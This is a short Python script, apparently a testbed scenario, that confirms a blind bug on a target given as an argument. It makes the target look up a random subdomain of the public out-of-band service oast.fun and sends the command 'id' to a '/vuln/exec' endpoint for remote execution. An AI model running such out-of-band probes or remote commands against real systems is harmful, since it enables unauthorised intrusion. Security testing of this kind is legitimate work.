"""Testbed scenario oob-own: confirms a blind bug through a public OOB service, on its own session."""

import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1]


def get(endpoint, **params):
    """GET on the target; returns the body, or None (and says why) on any failure."""
    url = BASE + endpoint + ("?" + urllib.parse.urlencode(params) if params else "")
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.read().decode(errors="replace")
    except OSError as exc:  # URLError and HTTPError are OSErrors
        print(f"[-] {endpoint}: {exc}")
        return None

import secrets
import socket

# Open "our own" session first, as an interactsh client would (register with the server).
try:
    socket.create_connection(("oast.fun", 443), timeout=5).close()
except OSError as exc:
    print(f"[-] oast.fun: {exc}")
print(get("/vuln/dns", name=f"{secrets.token_hex(6)}.oast.fun"))
print(get("/vuln/exec", cmd="id"))
